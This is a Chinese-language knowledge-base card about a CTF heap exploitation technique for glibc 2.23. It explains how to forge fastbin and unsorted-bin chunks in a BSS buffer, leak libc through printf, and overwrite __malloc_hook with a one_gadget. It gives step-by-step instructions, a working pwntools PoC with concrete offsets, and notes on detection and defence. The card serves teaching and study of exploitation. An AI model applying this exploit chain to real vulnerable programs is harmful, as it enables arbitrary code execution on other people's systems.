---
id: binary-pwn-heap-bss-name-fake-chunk-unsorted-leak-malloc-hook
title: 无 show 但全局 name 可写可打印：fastbin dup 把 BSS 假块取出后改 size 伪造 unsorted 块，free 后借 printf(name) 泄露 libc 并打 __malloc_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: bss-name-fake-chunk-fastbin-dup-unsorted-free-printf-leak-malloc-hook
tags:
- pwn
- heap
- glibc223
- fastbin
- double-free
- unsorted-bin
- bss
- fake-chunk
- libc-leak
- malloc-hook
- one-gadget
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
affected_versions: glibc 2.23（原文题目环境 2.23-0ubuntu11.3）
verification:
  verified_by: verifier-V1024
  verified_at: '2026-12-10T04:15:07+08:00'
  notes: 已对照原文与截图核对：图02 菜单 1 new/2 delete/3 change your name/4 exit；图04 add 校验 size>0x80 或 <=0 报错、qword_6021A0[v3]=malloc；图06 free 校验 index>=16、不置空 UAF；图08 启动 read(0,&name,0xD0)；图10 索引上限 15（16 个）；图12 change name read 0xD0 + printf(Ah, right! nice to see you %s!, name)；图14 fastbin 0->1->0 环；图17 假块 size 0x61；图21 tele 0x6021a0 确认全局指针数组；图31 libc_base/one_gadget f1247/malloc_hook；图33 malloc_hook-0x23+8 处 0x7f 充当 size。fastbin dup 链 BSS→改 0x91+两枚 0x11→free 进 unsorted→printf(name) 泄露→二次 dup 打 malloc_hook 与原文 exp 逐句一致。affected_versions 按原文 2.23-0ubuntu11.3 保留。dedup 除自匹配外均为 related（UAF+show、House of Orange、stdout 爆破等不同链）；未本机复跑。
url: /docs/binary/pwn/heap/binary-pwn-heap-bss-name-fake-chunk-unsorted-leak-malloc-hook/
draft: false
kb_aliases:
- 无 show 泄露 libc
- BSS 假块进 unsorted bin
- name 全局变量泄露
- 伪造连续三个 chunk
- 0x91 假块
- malloc_hook one_gadget
---

## 一句话结论

glibc 2.23、No PIE 的堆题没有 show，但存在一个位于 BSS、既能写入又会被 `printf("%s")` 输出的全局 name 缓冲区时，可以用 UAF 做 fastbin double free，把 name 处伪造的 fastbin 假块（size=0x61，对应 0x50 请求）分配出来；随后通过修改 name 把该假块 size 改为 0x91，并在其后伪造两枚 raw size=0x11 的假 chunk，即可把这块 BSS 内存 `free` 进 unsorted bin，让 fd/bk 变成 `main_arena` 指针；再借 `printf(name)` 把该指针当字符串打印出来得到 libc 基址，最后第二次 fastbin dup 把 `__malloc_hook` 写成 one_gadget 拿 shell。

## 原理

- **程序原语**：菜单 1 add（`0 < size <= 0x80`，最多 16 个指针，全局指针数组在 0x6021a0）、2 delete（`free(ptr[idx])` 后不置空，形成 UAF）、3 change name（`read(0, name, 0xD0)` 后 `printf("Ah, right! nice to see you %s!\n", name)`）、4 exit。name 是 BSS 全局缓冲区（本例 0x6020c0），启动时同样 `read(0, &name, 0xD0)`。保护：Partial RELRO、Canary、NX、No PIE，GOT 可写。
- **无 show 的泄露困局**：free 后没有任何接口能回显 chunk 内容，唯一的输出点是 name 的 `printf("%s")`。因此必须把 libc 指针搬进 name 缓冲区本身。
- **fastbin dup 链入 BSS**：`free(0); free(1); free(0)` 在旧版 fastbin 上形成 `0→1→0` 循环链（只检查链表头，第三次 free 0 时头是 1，通过）。随后第一次 `add(0x50, p64(0x6020c0))` 取回 chunk0 并改写其 fd 为 name 地址；之后依次 malloc 会返回 1、0，再返回假块，malloc 的用户指针为 `0x6020c0+0x10=0x6020d0`。返回假块前，name 起始处必须已写好 `prev_size=0、size=0x61`（0x61 落在 0x50 请求对应的 fastbin 尺寸 0x60 范围且 PREV_INUSE=1），否则 malloc 报 `malloc(): memory corruption (fast)`。
- **改 size 后 free 进 unsorted bin**：`free` 走 small/unsorted 的 normal 分支时会对 `nextchunk = fake + chunksize` 做检查：`nextchunk` 的 `PREV_INUSE` 必须为 1；`nextchunk` 的 size 不能 ≤ `2*SIZE_SZ`（16）也不能 ≥ `av->system_mem`。因此把假块 size 改为 0x91（chunksize 0x90，nextchunk 落在 0x602150），并在 0x602150、0x602170 两处各伪造一枚 raw size=0x11 的 chunk：0x11 的 PREV_INUSE=1，原始值 0x11 > 0x10，可同时绕过这两项检查。若只把假块改为 0x91 而不伪造后续 chunk，free 直接报 `double free or corruption (!prev)`。
- **泄露**：假块进入 unsorted bin 后，`_int_free` 在其 fd/bk（0x6020d0/0x6020d8）写入 unsorted bin 头指针（本例 `main_arena+0x58`，对应该 libc 的 `libc+0x3c4b78`）。由于 name 是 C 字符串打印，先用 change name 把 name 前 0x10 字节（prev_size/size 字段）填成 `'a'`，避免 `printf` 在 0 字节处截断；随后 `printf("%s", name)` 依次输出 `'a'*0x10` + 指针字节，`recvuntil('\x7f')` 截取低 6 字节即可算出 libc 基址。
- **泄露后恢复**：change name 会同时改写假块的 prev_size/size；原文泄露后立即写回 `p64(0)+p64(0x91)`，让 unsorted bin 中这块假 chunk 的头部重新合法，否则后续 malloc 扫描 unsorted bin 时会因 size 被 `'a'` 覆盖而报错/崩溃。
- **收尾打 `__malloc_hook`**：用同样的 `free(A);free(B);free(A)` fastbin dup，把 fd 改为 `__malloc_hook-0x23`——该地址 +8 处恰好有一个来自 libc 数据的 `0x7f` 字节充当合法 fastbin size（0x70 档）；malloc 返回用户指针 `__malloc_hook-0x13`，写入 `b'a'*0x13 + p64(one_gadget)` 即覆盖 `__malloc_hook`。由于 add 函数先 malloc 再 read 内容，触发点在发送 size 之后的 malloc 调用，原文把 add 拆成先发菜单 1、再发 size 来触发。

## 触发条件

- glibc 2.23（无 tcache；原文题目环境 2.23-0ubuntu11.3，`__malloc_hook` 仍存在）。
- No PIE，BSS 地址固定；存在一个内容可控且会被以 `%s`/定长方式打印的全局缓冲区（本例 name），且可写长度足够放下伪造的三枚 chunk（本例 0xD0）。
- add 限制在 fastbin 尺寸（≤0x80）；delete 后指针不置空（UAF），且可重复 free 同一 chunk 构造 dup。
- 目标 libc 已知：`__malloc_hook` 偏移、one_gadget、unsorted bin fd 的 `main_arena` 偏移（本例 0x3c4b78）。
- 假块的 size 字节必须与所申请的 fastbin 档匹配（0x50 请求 → 0x60 档 → 0x61），且后续伪造 chunk 的 size 原始值要大于 0x10。

## 利用步骤

1. 启动时向 name 写 `p64(0) + p64(0x61)`，预置 fastbin 假块头（0x6020c0）。
2. `add(0x50)` 三次、`add(0x60)` 一次；`free(0); free(1); free(0)` 形成 fastbin dup。
3. `add(0x50, p64(0x6020c0))` 取回 chunk0 并改写 fd；再 `add(0x50)` 两次取回 1、0；第四次同尺寸 add 返回假块（本例 idx 7，用户指针 0x6020d0）。
4. change name 重写整段 name，构造三枚连续假 chunk：`p64(0)+p64(0x91)+p64(0x602150)+b'a'*0x78+p64(0)+p64(0x11)+p64(0x602170)+b'a'*8+p64(0)+p64(0x11)+b'a'*0x10`。
5. `free(7)` 把假块释放进 unsorted bin（gdb 中 unsorted bin 双向链表出现 0x6020c0 与 libc 指针互指）。
6. change name 写 `b'a'*0x10` 防止打印截断；读取 `printf` 输出，`libc_base = u64(io.recvuntil('\x7f')[-6:].ljust(8,b'\x00')) - 0x3c4b78`。
7. change name 写回 `p64(0)+p64(0x91)` 恢复假块头部。
8. 再申请三个 0x60 块并 `free(x); free(y); free(x)` 做 fastbin dup；`add(0x60, p64(malloc_hook-0x23))` 改 fd，随后两次 add 取回，第四次 add 写入 `b'a'*0x13 + p64(one_gadget)`。
9. 发送 add 菜单与 size 触发 malloc（`__malloc_hook` 在 read 内容前执行）→ one_gadget。

## PoC

```python
# 关键步骤（glibc 2.23，No PIE；地址/偏移按原文题目环境）
io.recvuntil('>')
io.send(p64(0) + p64(0x61))          # name 预置假块头
for _ in range(3): add(0x50, 'aaaa')  # 0,1,2
add(0x60, 'aaaa')                     # 3
free(0); free(1); free(0)             # fastbin dup: 0->1->0
add(0x50, p64(0x6020c0))              # 取回 0 并改 fd 指向 BSS name
add(0x50, 'aaaa'); add(0x50, 'aaaa')  # 取回 1、0
add(0x50, 'a')                        # 返回 BSS 假块 (idx 7)

edit(p64(0) + p64(0x91) + p64(0x602150) + b'a'*0x78 +
     p64(0) + p64(0x11) + p64(0x602170) + b'a'*8 +
     p64(0) + p64(0x11) + b'a'*0x10)  # 改造为 0x91 + 两枚 0x11 假块
free(7)                               # 假块进入 unsorted bin
edit(b'a'*0x10)                       # 防止 printf 在 0 字节截断
libc_base = u64(io.recvuntil('\x7f')[-6:].ljust(8, b'\x00')) - 0x3c4b78
edit(p64(0) + p64(0x91))              # 恢复假块头部

malloc_hook = libc_base + libc.sym['__malloc_hook']
one_gadget = libc_base + 0xf1247      # 原文 libc 的 one_gadget[3]
add(0x60, 'bbbb'); add(0x60, 'bbbb'); add(0x60, 'bbbb')
free(9); free(10); free(9)            # 再次 fastbin dup
add(0x60, p64(malloc_hook - 0x23))    # __malloc_hook-0x23 处 +8 字节为 0x7f，充当合法 size
add(0x60, 'aaaa'); add(0x60, 'aaaa')
add(0x60, b'a'*0x13 + p64(one_gadget))  # 覆盖 __malloc_hook
io.sendlineafter('>', '1'); io.sendlineafter('>', str(32))  # 下一次 malloc 触发 one_gadget
```

## 变体与关联

- 同文章另一题（pwnable.tw tcache_tear，glibc 2.27）把 fastbin dup 换成 tcache dup、假块 size 取 0x501（large bin 范围，避开 tcache），同样借 BSS 可打印缓冲区泄露 libc，见 [[binary-pwn-heap-tcache-tear-bss-fake-large-unsorted-leak-freehook]]。
- 单纯用 fastbin dup 把 BSS 假块分配出来做任意地址写，见 [[binary-pwn-heap-fastbin-dup-bss-chunk-arbitrary-alloc]] 与 [[binary-pwn-heap-fastbin-fd-fake-chunk-bss-arbitrary-alloc]]；本卡的增量是「把 BSS 假块再 free 进 unsorted bin 换取 libc 泄露」，解决无 show 问题。
- 伪造 unsorted 块绕过 free 合并/尺寸检查的另一种做法（堆上、靠下下个 chunk 的 PREV_INUSE=1），见 [[binary-pwn-heap-fake-unsorted-chunk-prev-inuse-merge-bypass]]；本卡在 BSS 连续伪造三枚 chunk，靠 nextchunk 原始 size 0x11>0x10 通过。
- 无 show 的其它泄露路线：stdout 部分覆写/爆破 [[binary-pwn-heap-stdout-partial-overwrite-libc-leak]]、[[binary-pwn-heap-no-show-fastbin-unsorted-overlap-stdout-bruteforce-malloc-hook]]。原文另给的 stdout 爆破思路需要 17 个 chunk，超过本题 16 个 idx 上限，未采用。
- `__malloc_hook` + one_gadget 常规收尾见 [[binary-pwn-heap-glibc223-uaf-fastbin-dup-malloc-hook-realloc-onegadget]]。
- 边界：换到 `_int_free` 对 nextchunk 使用 `chunksize_nomask` 的新版本时，0x11 会被归一为 0x10 触发 `free(): invalid next size (normal)`，需加大后续假块 size（如同文章 2.27 例题改用 0x21）；2.26+ 引入 tcache 后需先填满 tcache 或改打 tcache；2.32+ fastbin 有 safe-linking；glibc 2.34 起移除 `__malloc_hook`。

## 检测与防御

- **代码侧**：delete 后立即置空指针并标记状态；edit/change 不得作用于已释放对象；输出全局缓冲区时使用定长或 `%.*s`，不要在 BSS 保留「可写 + 可打印 + 与堆结构相邻」的缓冲区。
- **分配器/加固**：升级 glibc（tcache、safe-linking、更严格的 `_int_free` next-chunk 检查）；开启 PIE 隐藏 BSS 地址、Full RELRO 保护 GOT；启用 `MALLOC_CHECK_`/hardened allocator。
- **检测特征**：fastbin fd 指向 .bss 等非堆地址；BSS 中出现形如 0x91/0x11 的 chunk size 序列；unsorted bin 中出现非堆地址的 chunk；`__malloc_hook` 被写入非 libc 值；free 报 `double free or corruption (!prev)`、`free(): invalid next size (normal)`、malloc 报 `memory corruption (fast)`。
